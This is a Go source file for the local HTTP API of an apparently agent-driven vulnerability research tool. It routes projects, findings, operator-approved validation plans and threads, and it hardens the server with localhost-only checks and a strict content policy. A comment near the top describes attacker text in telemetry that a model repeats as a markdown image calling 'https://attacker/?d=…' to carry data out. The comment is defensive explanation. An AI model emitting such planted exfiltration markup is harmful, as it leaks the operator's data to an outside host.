// Package api is the local HTTP server: JSON endpoints, a server-sent event
// stream per thread, and the embedded web UI.
package api

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/redrix-dev/theseus/internal/config"
	"github.com/redrix-dev/theseus/internal/engine"
	"github.com/redrix-dev/theseus/internal/kb"
	"github.com/redrix-dev/theseus/internal/pack"
	"github.com/redrix-dev/theseus/internal/store"
)

// Server serves the API and the UI.
type Server struct {
	E  *engine.Engine
	UI fs.FS
}

// Handler builds the mux.
func (s *Server) Handler() http.Handler {
	m := http.NewServeMux()
	m.HandleFunc("GET /api/state", s.state)
	m.HandleFunc("GET /api/health", s.health)
	m.HandleFunc("PUT /api/profiles", s.putProfiles)
	m.HandleFunc("PUT /api/models", s.putModels)
	m.HandleFunc("POST /api/profiles/probe", s.probeToolCalling)
	m.HandleFunc("POST /api/projects", s.createProject)
	m.HandleFunc("PUT /api/projects/{id}", s.putProject)
	m.HandleFunc("DELETE /api/projects/{id}", s.deleteProject)
	m.HandleFunc("GET /api/projects/{id}/inference", s.inferenceStatus)
	m.HandleFunc("POST /api/projects/{id}/inference/preview", s.inferencePreview)
	m.HandleFunc("POST /api/projects/{id}/inference/authorize", s.inferenceAuthorize)
	m.HandleFunc("POST /api/projects/{id}/inference/revoke", s.inferenceRevoke)
	m.HandleFunc("GET /api/projects/{id}/inference/activity", s.inferenceActivity)
	m.HandleFunc("GET /api/projects/{id}/tools", s.tools)
	m.HandleFunc("GET /api/projects/{id}/kb", s.kb)
	m.HandleFunc("POST /api/projects/{id}/kb/reverify", s.reverifyKb)
	m.HandleFunc("POST /api/projects/{id}/claims/{cid}/artifacts", s.uploadArtifact)
	m.HandleFunc("GET /api/projects/{id}/artifacts/{aid}/blob", s.artifactBlob)
	m.HandleFunc("DELETE /api/projects/{id}/artifacts/{aid}", s.deleteArtifact)
	m.HandleFunc("GET /api/projects/{id}/assertions", s.assertions)
	m.HandleFunc("PUT /api/projects/{id}/assertions/{fid}/status", s.setAssertionStatus)
	m.HandleFunc("PUT /api/projects/{id}/assertions/{fid}/submission", s.setAssertionSubmission)
	m.HandleFunc("GET /api/projects/{id}/assertions/{fid}/report", s.assertionReport)
	m.HandleFunc("POST /api/projects/{id}/assertions/{fid}/plan", s.draftProcedure)
	m.HandleFunc("POST /api/projects/{id}/assertions/{fid}/thread", s.openExecutionThread)
	m.HandleFunc("GET /api/projects/{id}/plans", s.plans)
	m.HandleFunc("PUT /api/projects/{id}/plans/{pid}/status", s.setPlanStatus)
	m.HandleFunc("POST /api/projects/{id}/plans/{pid}/execute", s.executeProcedure)
	m.HandleFunc("POST /api/projects/{id}/plans/{pid}/resume", s.resumePlan)
	m.HandleFunc("POST /api/projects/{id}/plans/{pid}/abort", s.abortPlan)
	m.HandleFunc("GET /api/projects/{id}/plans/{pid}/runs", s.planRuns)
	m.HandleFunc("GET /api/projects/{id}/plans/{pid}/runs/export", s.planReplay)
	m.HandleFunc("GET /api/projects/{id}/threads", s.threads)
	m.HandleFunc("POST /api/projects/{id}/threads", s.createThread)
	m.HandleFunc("GET /api/projects/{id}/calls", s.calls)
	m.HandleFunc("GET /api/calls/{id}", s.call)
	m.HandleFunc("GET /api/threads/{id}/events", s.events)
	m.HandleFunc("GET /api/threads/{id}/stream", s.stream)
	m.HandleFunc("POST /api/threads/{id}/messages", s.send)
	m.HandleFunc("POST /api/threads/{id}/stop", s.stop)
	m.HandleFunc("DELETE /api/threads/{id}", s.deleteThread)
	m.HandleFunc("GET /api/fs", s.listDir)
	s.incidentRoutes(m)
	if s.UI != nil {
		files := http.FileServerFS(s.UI)
		m.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
			// An unknown API path is a 404, never the single-page app: after a
			// route rename a stale client must see a missing endpoint, not
			// HTML that looks like success.
			if strings.HasPrefix(r.URL.Path, "/api/") {
				fail(w, 404, errors.New("unknown endpoint "+r.URL.Path))
				return
			}
			// Single-page app: unknown paths get index.html.
			if _, err := fs.Stat(s.UI, strings.TrimPrefix(r.URL.Path, "/")); err != nil || r.URL.Path == "/" {
				r2 := r.Clone(r.Context())
				r2.URL.Path = "/"
				files.ServeHTTP(w, r2)
				return
			}
			files.ServeHTTP(w, r)
		})
	}
	return localOnly(securityHeaders(m))
}

// contentPolicy confines the page to its own origin. Model output, evidence
// quotes and incident reports are rendered as Markdown, and their text can be
// written by an attacker (telemetry is attacker-influenced; a model can repeat
// it). Without this, a planted ![](https://attacker/?d=…) makes the operator's
// browser send data out of a local_only tool. img-src and connect-src are the
// load-bearing lines; the rest keep the page from loading or framing anything
// else.
const contentPolicy = "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; " +
	"font-src 'self' data:; media-src 'self' blob:; connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'"

func securityHeaders(h http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hd := w.Header()
		hd.Set("Content-Security-Policy", contentPolicy)
		hd.Set("X-Content-Type-Options", "nosniff")
		hd.Set("Referrer-Policy", "no-referrer")
		hd.Set("X-Frame-Options", "DENY")
		h.ServeHTTP(w, r)
	})
}

// localOnly refuses requests whose Host is not a loopback name (DNS
// rebinding) and cross-origin writes (a web page posting to localhost).
func localOnly(h http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if !loopbackHost(r.Host) {
			http.Error(w, "THESEUS only answers on localhost", http.StatusForbidden)
			return
		}
		if r.Method != http.MethodGet && r.Method != http.MethodHead {
			if o := r.Header.Get("Origin"); o != "" {
				u, err := url.Parse(o)
				if err != nil || !loopbackHost(u.Host) {
					http.Error(w, "cross-origin request refused", http.StatusForbidden)
					return
				}
			}
		}
		h.ServeHTTP(w, r)
	})
}

func loopbackHost(hostport string) bool {
	host := hostport
	if h, _, err := net.SplitHostPort(hostport); err == nil {
		host = h
	}
	host = strings.Trim(host, "[]")
	if host == "localhost" {
		return true
	}
	ip := net.ParseIP(host)
	return ip != nil && ip.IsLoopback()
}

func contains(xs []string, s string) bool {
	for _, x := range xs {
		if x == s {
			return true
		}
	}
	return false
}

func mustEncode(v any) json.RawMessage {
	b, _ := json.Marshal(v)
	return b
}

func writeJSON(w http.ResponseWriter, v any) {
	// charset matters: Windows PowerShell 5.1 decodes JSON without one as
	// Latin-1, turning "…" into "â€¦".
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	_ = json.NewEncoder(w).Encode(v)
}

func writeJSONStatus(w http.ResponseWriter, code int, v any) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(v)
}

func fail(w http.ResponseWriter, code int, err error) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
}

func readJSON(r *http.Request, v any) error {
	defer r.Body.Close()
	dec := json.NewDecoder(http.MaxBytesReader(nil, r.Body, 4<<20))
	return dec.Decode(v)
}

// ---- config ----

type profileView struct {
	config.Profile
	HasKey   bool `json:"has_key"`
	ClearKey bool `json:"clear_key,omitempty"`
}

type profileEdit struct {
	profileView
	OriginalName string `json:"original_name"`
}

type connectionView struct {
	config.Connection
	HasKey bool `json:"has_key"`
}

type connectionEdit struct {
	connectionView
	FromProfile string `json:"from_profile,omitempty"`
	ClearKey    bool   `json:"clear_key,omitempty"`
}

func (s *Server) state(w http.ResponseWriter, _ *http.Request) {
	app := s.E.Cfg.Get()
	p := s.E.Packs.Default()
	ps := make([]profileView, 0, len(app.Profiles))
	for _, p := range app.Profiles {
		v := profileView{Profile: p, HasKey: p.APIKey != ""}
		v.APIKey = "" // never sent to the browser
		ps = append(ps, v)
	}
	connections := make([]connectionView, 0, len(app.Connections))
	for _, c := range app.Connections {
		view := connectionView{Connection: c, HasKey: c.APIKey != ""}
		view.APIKey = ""
		connections = append(connections, view)
	}
	writeJSON(w, map[string]any{
		"profiles":    ps,
		"connections": connections,
		"projects":    normalizeProjects(app.Projects),
		"running":     s.E.Running(),
		"defaults": map[string]any{
			"lead_prompt":    p.Prompts.Lead,
			"worker_prompt":  p.Prompts.Worker,
			"dynamic_prompt": p.Prompts.Dynamic,
		},
		"pack":       packView(p),
		"packs":      s.E.Packs.IDs(),
		"pack_views": s.packViews(),
		"inference":  s.inferenceLabels(),
	})
}

// packView is the vocabulary the UI renders: the registries it would otherwise
// hardcode. Until the views read it, it is the payload phase 4 is copy-only.
func packView(p *pack.Pack) map[string]any {
	lanes := p.Lanes
	if lanes == nil {
		lanes = []pack.Lane{} // empty = every lane; never null (the UI maps over it)
	}
	return map[string]any{
		"id":               p.ID,
		"name":             p.Name,
		"sources":          p.Provenance,
		"outcomes":         p.Outcomes,
		"assessment":       p.Assessment,
		"artifacts":        p.Artifacts,
		"disclosure_label": p.DisclosureLabel,
		"lanes":            lanes,
		"read_only":        p.ReadOnly,
		"data_policy":      p.DataPolicy,
		"telemetry":        usesTelemetry(p),
	}
}

// packViews is every registered pack's view, keyed by id, so the UI renders a
// project in its own pack's words. "pack" alone is the default pack: a SecDef
// project read with it showed reverse-engineering labels.
func (s *Server) packViews() map[string]any {
	out := map[string]any{}
	for _, id := range s.E.Packs.IDs() {
		if p, err := s.E.Packs.Get(id); err == nil {
			out[id] = packView(p)
		}
	}
	return out
}

// normalizeProjects turns nil slices into empty ones. Go encodes a nil
// slice as null, and the UI calls .find/.map on these lists: a fresh install
// (no projects yet) rendered a blank page until this existed.
func normalizeProjects(in []config.Project) []config.Project {
	out := make([]config.Project, 0, len(in))
	for _, w := range in {
		if w.MCP == nil {
			w.MCP = []config.MCPServer{}
		}
		if w.Lead.Tools == nil {
			w.Lead.Tools = []string{}
		}
		if w.Worker.Tools == nil {
			w.Worker.Tools = []string{}
		}
		if w.DynamicRole.Tools == nil {
			w.DynamicRole.Tools = []string{}
		}
		out = append(out, w)
	}
	return out
}

// putProfiles replaces the profile list. An empty api_key keeps the stored
// key for a profile of the same name (or original_name) unless clear_key is set.
func (s *Server) putProfiles(w http.ResponseWriter, r *http.Request) {
	var in []profileEdit
	if err := readJSON(r, &in); err != nil {
		fail(w, 400, err)
		return
	}
	err := s.E.Cfg.Update(func(a *config.App) error {
		applyProfiles(a, in)
		return nil
	})
	if err != nil {
		fail(w, 400, err)
		return
	}
	s.state(w, r)
}

func (v profileEdit) withStoredKey(a config.App) config.Profile {
	p := v.Profile
	if p.ConnectionID != "" {
		p.APIKey, p.BaseURL = "", ""
	} else if v.ClearKey {
		p.APIKey = ""
	} else if p.APIKey == "" {
		name := v.OriginalName
		if name == "" {
			name = p.Name
		}
		if old, ok := a.Profile(name); ok {
			p.APIKey = old.APIKey
		}
	}
	return p
}

func applyProfiles(a *config.App, in []profileEdit) {
	next := make([]config.Profile, 0, len(in))
	renamed := map[string]string{}
	for _, v := range in {
		next = append(next, v.withStoredKey(*a))
		if v.OriginalName != "" && v.OriginalName != v.Name {
			renamed[v.OriginalName] = v.Name
		}
	}
	for i := range a.Projects {
		ws := &a.Projects[i]
		for _, role := range []*config.Role{&ws.Lead, &ws.Worker, &ws.DynamicRole} {
			if name, ok := renamed[role.Profile]; ok {
				role.Profile = name
			}
		}
	}
	a.Profiles = next
}

func (s *Server) putModels(w http.ResponseWriter, r *http.Request) {
	var in struct {
		Profiles    []profileEdit    `json:"profiles"`
		Connections []connectionEdit `json:"connections"`
	}
	if err := readJSON(r, &in); err != nil {
		fail(w, 400, err)
		return
	}
	if in.Profiles == nil || in.Connections == nil {
		fail(w, 400, errors.New("profiles and connections are required"))
		return
	}
	err := s.E.Cfg.Update(func(a *config.App) error {
		old := map[string]config.Connection{}
		for _, c := range a.Connections {
			old[c.ID] = c
		}
		connections := make([]config.Connection, 0, len(in.Connections))
		for _, edit := range in.Connections {
			c := edit.Connection
			c.BaseURL = strings.TrimRight(strings.TrimSpace(c.BaseURL), "/")
			previous := old[c.ID]
			switch {
			case edit.ClearKey:
				c.APIKey = ""
			case c.APIKey != "":
			case edit.FromProfile != "":
				source, ok := a.Profile(edit.FromProfile)
				if !ok || source.APIKey == "" || source.ConnectionID != "" {
					return fmt.Errorf("profile %q has no standalone saved key", edit.FromProfile)
				}
				if c.BaseURL != strings.TrimRight(strings.TrimSpace(source.BaseURL), "/") {
					return fmt.Errorf("connection %q must use the source profile's base URL to reuse its key", c.Name)
				}
				c.APIKey = source.APIKey
			default:
				if previous.APIKey != "" && c.BaseURL != previous.BaseURL {
					return fmt.Errorf("connection %q needs a replacement key or Forget key when changing its base URL", c.Name)
				}
				c.APIKey = previous.APIKey
			}
			connections = append(connections, c)
		}
		a.Connections = connections
		applyProfiles(a, in.Profiles)
		return nil
	})
	if err != nil {
		fail(w, 400, err)
		return
	}
	s.state(w, r)
}

func (s *Server) probeToolCalling(w http.ResponseWriter, r *http.Request) {
	var v profileEdit
	if err := readJSON(r, &v); err != nil {
		fail(w, 400, err)
		return
	}
	a := s.E.Cfg.Get()
	p, err := a.ResolveProfile(v.withStoredKey(a))
	if err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, engine.ProbeToolCalling(r.Context(), p))
}

func (s *Server) createProject(w http.ResponseWriter, r *http.Request) {
	var in struct {
		Name       string `json:"name"`
		ProjectDir string `json:"project_dir"`
		Pack       string `json:"pack"`
	}
	if err := readJSON(r, &in); err != nil {
		fail(w, 400, err)
		return
	}
	p, err := s.E.Packs.Get(in.Pack)
	if err != nil {
		fail(w, 400, err)
		return
	}
	if strings.TrimSpace(in.Name) == "" {
		in.Name = filepath.Base(in.ProjectDir)
	}
	if in.ProjectDir != "" {
		if st, err := os.Stat(in.ProjectDir); err != nil || !st.IsDir() {
			fail(w, 400, fmt.Errorf("project folder %q does not exist", in.ProjectDir))
			return
		}
	}
	ws := config.DefaultProject(p, in.Name, in.ProjectDir)
	app := s.E.Cfg.Get()
	if len(app.Profiles) > 0 {
		ws.Lead.Profile, ws.Worker.Profile = app.Profiles[0].Name, app.Profiles[0].Name
	}
	if err := s.E.Cfg.Update(func(a *config.App) error { a.Projects = append(a.Projects, ws); return nil }); err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, ws)
}

func (s *Server) putProject(w http.ResponseWriter, r *http.Request) {
	var ws config.Project
	if err := readJSON(r, &ws); err != nil {
		fail(w, 400, err)
		return
	}
	ws.ID = r.PathValue("id")
	// A project may only name a pack this binary knows. Saving an unknown id
	// would fail at the next run, after the operator thought it was set.
	if _, err := s.E.Packs.Get(ws.Pack); err != nil {
		fail(w, 400, err)
		return
	}
	err := s.E.Cfg.Update(func(a *config.App) error {
		for i := range a.Projects {
			if a.Projects[i].ID == ws.ID {
				// The inference policy is not part of a settings save: it
				// changes only through the policy service, which records a
				// decision (POST …/inference/authorize, /revoke).
				ws.DataPolicy, ws.Inference = a.Projects[i].DataPolicy, a.Projects[i].Inference
				a.Projects[i] = ws
				return nil
			}
		}
		return fmt.Errorf("project %s not found", ws.ID)
	})
	if err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, ws)
}

func (s *Server) deleteProject(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	err := s.E.Cfg.Update(func(a *config.App) error {
		out := a.Projects[:0]
		for _, ws := range a.Projects {
			if ws.ID != id {
				out = append(out, ws)
			}
		}
		a.Projects = out
		return nil
	})
	if err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, map[string]bool{"ok": true})
}

func (s *Server) project(w http.ResponseWriter, r *http.Request) (config.Project, bool) {
	ws, ok := s.E.Cfg.Get().Project(r.PathValue("id"))
	if !ok {
		fail(w, 404, errors.New("project not found"))
	}
	return ws, ok
}

func (s *Server) tools(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	cat, err := s.E.Catalog(r.Context(), ws, r.URL.Query().Get("refresh") == "1")
	if err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, cat)
}

func (s *Server) kb(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	questions, err := s.E.DB.Questions(ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	claims, err := s.E.DB.Claims(ws.ID, r.URL.Query().Get("address"))
	if err != nil {
		fail(w, 500, err)
		return
	}
	coverage, err := s.E.DB.CoverageList(ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	cases, err := s.E.DB.Objectives(ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	artifacts, err := s.E.DB.ProjectArtifacts(ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	// Each proven question carries the independence vector of its cited
	// claims: the same numbers the report shows, computed from the record.
	views := make([]questionView, 0, len(questions))
	for _, q := range questions {
		v := questionView{Question: q, RefusalTrace: q.RefusalTrace}
		if len(q.ProofClaims) > 0 {
			var cited []store.Claim
			for _, id := range q.ProofClaims {
				if c, err := s.E.DB.Claim(ws.ID, id); err == nil {
					cited = append(cited, c)
				}
			}
			if corr, err := kb.Corroborate(s.E.DB, ws.ID, cited); err == nil {
				v.Corroboration = &corr
			}
		}
		views = append(views, v)
	}
	writeJSON(w, map[string]any{"objectives": cases, "questions": views, "claims": claims, "coverage": coverage, "artifacts": artifacts})
}

// questionView is a question plus the corroboration vector of its proof set.
type questionView struct {
	store.Question
	Corroboration *kb.Corroboration   `json:"corroboration,omitempty"`
	RefusalTrace  *store.RefusalTrace `json:"refusal_trace,omitempty"`
}

// fid64 reads the finding id from the route.
func fid64(r *http.Request) int64 {
	id, _ := strconv.ParseInt(r.PathValue("fid"), 10, 64)
	return id
}

// reverifyKb runs the evidence re-verify pass: every unverified observed
// claim's quote is re-checked against its thread's recorded tool output.
func (s *Server) reverifyKb(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	p, err := s.E.Packs.Resolve(ws.Pack, pack.LaneStatic)
	if err != nil {
		fail(w, 400, err)
		return
	}
	checked, fixed, err := kb.Reverify(p, s.E.DB, ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, map[string]any{"checked": checked, "fixed": fixed})
}

// findings lists the project's disclosure objects with their lifecycle.
func (s *Server) assertions(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	fs, err := s.E.DB.Assertions(ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, fs)
}

// setAssertionSubmission records where an assertion was sent and what came
// back. It is operator data: an agent never submits anything.
func (s *Server) setAssertionSubmission(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	var in struct {
		Program     string `json:"program"`
		Response    string `json:"response"`
		DuplicateOf int64  `json:"duplicate_of"`
	}
	if err := readJSON(r, &in); err != nil {
		fail(w, 400, err)
		return
	}
	if err := s.E.DB.SetAssertionSubmission(ws.ID, fid64(r), strings.TrimSpace(in.Program), strings.TrimSpace(in.Response), in.DuplicateOf); err != nil {
		fail(w, 400, err)
		return
	}
	a, err := s.E.DB.Assertion(ws.ID, fid64(r))
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, a)
}

func (s *Server) setAssertionStatus(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	var body struct {
		Status string `json:"status"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil || body.Status == "" {
		fail(w, 400, fmt.Errorf("status is required"))
		return
	}
	// The lifecycle is the pack's, not this file's: a pack with no disclosure
	// process has no status to set.
	p, err := s.E.Packs.Get(ws.Pack)
	if err != nil {
		fail(w, 400, err)
		return
	}
	allowed := false
	for _, st := range p.AssertionStatuses {
		if st == body.Status {
			allowed = true
			break
		}
	}
	if !allowed {
		fail(w, 400, fmt.Errorf("status must be one of %s", strings.Join(p.AssertionStatuses, ", ")))
		return
	}
	if err := s.promotionAllowed(p, ws.ID, fid64(r), body.Status); err != nil {
		fail(w, 400, err)
		return
	}
	if err := s.E.DB.SetAssertionStatus(ws.ID, fid64(r), body.Status, p.AssertionStatuses); err != nil {
		fail(w, 400, err)
		return
	}
	f, err := s.E.DB.Assertion(ws.ID, fid64(r))
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, f)
}

// promotionAllowed applies the pack's assessment threshold: moving an
// assertion past the first status needs its assessment at or above
// MinimumVerified. Recording and proving are never gated.
func (s *Server) promotionAllowed(p *pack.Pack, projectID string, id int64, status string) error {
	if p.Assessment.MinimumVerified <= 0 || len(p.AssertionStatuses) == 0 || status == p.AssertionStatuses[0] {
		return nil
	}
	a, err := s.E.DB.Assertion(projectID, id)
	if err != nil {
		return err
	}
	level := 0
	for i, l := range p.Assessment.Levels {
		if l == a.Assessment {
			level = i + 1
			break
		}
	}
	if level < p.Assessment.MinimumVerified {
		return fmt.Errorf("an assertion assessed %q cannot move to %q: this pack needs at least %q", a.Assessment, status, levelName(p.Assessment.Levels, p.Assessment.MinimumVerified))
	}
	return nil
}

func levelName(levels []string, n int) string {
	if n >= 1 && n <= len(levels) {
		return levels[n-1]
	}
	return fmt.Sprintf("level %d", n)
}

// assertionReport exports the disclosure document assembled from the
// assertion's receipts — the markdown a submission is written from.
func (s *Server) assertionReport(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	f, err := s.E.DB.Assertion(ws.ID, fid64(r))
	if err != nil {
		fail(w, 404, err)
		return
	}
	p, err := s.E.Packs.Resolve(ws.Pack, pack.LaneStatic)
	if err != nil {
		fail(w, 400, err)
		return
	}
	doc, err := kb.Report(p, s.E.DB, ws.ID, f)
	if err != nil {
		fail(w, 500, err)
		return
	}
	w.Header().Set("Content-Type", "text/markdown; charset=utf-8")
	w.Write([]byte(doc))
}

// draftPlan runs the vector planner for a finding: a fresh-context draft
// of the dynamic-validation plan, stored as DRAFT. Nothing executes.
// The operator approves it or refuses it; that signature is the gate.
func (s *Server) draftProcedure(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	plan, err := s.E.DraftProcedure(r.Context(), ws, fid64(r))
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, plan)
}

// plans lists the project's drafted dynamic-validation plans.
func (s *Server) plans(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	ps, err := s.E.DB.Procedures(ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, ps)
}

// setPlanStatus is the operator's signature on a plan. draft -> approved
// is the single gate that stands between the vector planner's drafts and
// (eventually) an executor: agents never approve plans.
func (s *Server) setPlanStatus(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	var body struct {
		Status       string `json:"status"`
		RefuseReason string `json:"refuse_reason"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil || body.Status == "" {
		fail(w, 400, fmt.Errorf("status is required"))
		return
	}
	pid, _ := strconv.ParseInt(r.PathValue("pid"), 10, 64)
	if err := s.E.DB.SetProcedureStatus(ws.ID, pid, body.Status, body.RefuseReason); err != nil {
		fail(w, 400, err)
		return
	}
	p, err := s.E.DB.Procedure(ws.ID, pid)
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, p)
}

// executeProcedure starts the courier on an approved plan. The store transition
// is the gate: drafts refuse.
func (s *Server) executeProcedure(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	pid, _ := strconv.ParseInt(r.PathValue("pid"), 10, 64)
	if err := s.E.ExecuteProcedure(ws, pid); err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, map[string]string{"status": "executing"})
}

// resumePlan continues a paused run past the failed step.
func (s *Server) resumePlan(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	pid, _ := strconv.ParseInt(r.PathValue("pid"), 10, 64)
	if err := s.E.ResumeProcedure(ws, pid); err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, map[string]string{"status": "resumed"})
}

// abortPlan cancels a run mid-flight. Aborted is final.
func (s *Server) abortPlan(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	pid, _ := strconv.ParseInt(r.PathValue("pid"), 10, 64)
	if err := s.E.AbortProcedure(ws, pid); err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, map[string]string{"status": "aborted"})
}

// planRuns lists the executed steps, with their outputs.
func (s *Server) planRuns(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	pid, _ := strconv.ParseInt(r.PathValue("pid"), 10, 64)
	if _, err := s.E.DB.Procedure(ws.ID, pid); err != nil {
		fail(w, 404, err)
		return
	}
	runs, err := s.E.DB.PlanRuns(pid)
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, runs)
}

// planReplay exports the validation-run appendix: every approved script,
// its exact output, exit code and duration, in order — the replayable
// record a program's reviewer reads.
func (s *Server) planReplay(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	pid, _ := strconv.ParseInt(r.PathValue("pid"), 10, 64)
	p, err := s.E.DB.Procedure(ws.ID, pid)
	if err != nil {
		fail(w, 404, err)
		return
	}
	doc, err := engine.ReplayAppendix(s.E.DB, ws.ID, p)
	if err != nil {
		fail(w, 500, err)
		return
	}
	w.Header().Set("Content-Type", "text/markdown; charset=utf-8")
	w.Write([]byte(doc))
}

// ---- threads ----

func (s *Server) threads(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	ts, err := s.E.DB.Threads(ws.ID)
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, ts)
}

func (s *Server) createThread(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	var in struct {
		Kind   string `json:"kind"`
		PlanID int64  `json:"plan_id"`
	}
	_ = readJSON(r, &in)
	if in.Kind == "" {
		in.Kind = "static"
	}
	if !contains(store.ThreadKinds, in.Kind) {
		fail(w, 400, fmt.Errorf("kind must be one of %s", strings.Join(store.ThreadKinds, ", ")))
		return
	}
	if err := s.E.RequireLane(ws, engine.ThreadLane(in.Kind)); err != nil {
		fail(w, 403, err)
		return
	}
	if in.Kind == "execution" && in.PlanID == 0 {
		fail(w, 400, errors.New("an execution thread needs a procedure: open it from the assertion (POST /assertions/{fid}/thread)"))
		return
	}
	t := store.Thread{ID: config.NewID(), ProjectID: ws.ID, Title: "New thread", Kind: in.Kind, PlanID: in.PlanID}
	t.SessionID = t.ID
	if err := s.E.DB.CreateThread(t); err != nil {
		fail(w, 500, err)
		return
	}
	t, _ = s.E.DB.Thread(t.ID)
	writeJSON(w, t)
}

// openExecutionThread is the Findings page's third door: an execution
// thread seeded from the finding and its newest approved plan.
func (s *Server) openExecutionThread(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	t, err := s.E.OpenExecutionThread(ws, fid64(r))
	if err != nil {
		fail(w, 400, err)
		return
	}
	writeJSON(w, t)
}

func (s *Server) deleteThread(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	s.E.Stop(id)
	if err := s.E.DB.DeleteThread(id); err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, map[string]bool{"ok": true})
}

func (s *Server) events(w http.ResponseWriter, r *http.Request) {
	evs, err := s.E.DB.Events(r.PathValue("id"))
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, evs)
}

func (s *Server) stream(w http.ResponseWriter, r *http.Request) {
	fl, ok := w.(http.Flusher)
	if !ok {
		fail(w, 500, errors.New("streaming unsupported"))
		return
	}
	w.Header().Set("Content-Type", "text/event-stream")
	w.Header().Set("Cache-Control", "no-cache")
	ch, cancel := s.E.Bus.Subscribe(r.PathValue("id"))
	defer cancel()
	ping := time.NewTicker(20 * time.Second)
	defer ping.Stop()
	fmt.Fprint(w, ": connected\n\n")
	fl.Flush()
	for {
		select {
		case <-r.Context().Done():
			return
		case <-ping.C:
			fmt.Fprint(w, ": ping\n\n")
			fl.Flush()
		case ev := <-ch:
			b, _ := json.Marshal(ev)
			fmt.Fprintf(w, "data: %s\n\n", b)
			fl.Flush()
		}
	}
}

func (s *Server) send(w http.ResponseWriter, r *http.Request) {
	var in struct {
		Text string `json:"text"`
	}
	if err := readJSON(r, &in); err != nil || strings.TrimSpace(in.Text) == "" {
		fail(w, 400, errors.New("text is required"))
		return
	}
	if err := s.E.Send(r.PathValue("id"), in.Text); err != nil {
		fail(w, 409, err)
		return
	}
	writeJSON(w, map[string]bool{"ok": true})
}

func (s *Server) stop(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, map[string]bool{"stopped": s.E.Stop(r.PathValue("id"))})
}

// ---- calls & context inspector ----

func (s *Server) calls(w http.ResponseWriter, r *http.Request) {
	ws, ok := s.project(w, r)
	if !ok {
		return
	}
	cs, err := s.E.DB.Calls(ws.ID, r.URL.Query().Get("thread"))
	if err != nil {
		fail(w, 500, err)
		return
	}
	writeJSON(w, cs)
}

func (s *Server) call(w http.ResponseWriter, r *http.Request) {
	id, _ := strconv.ParseInt(r.PathValue("id"), 10, 64)
	c, err := s.E.DB.Call(id)
	if err != nil {
		fail(w, 404, err)
		return
	}
	writeJSON(w, map[string]any{"call": c, "breakdown": Breakdown(c.Request)})
}

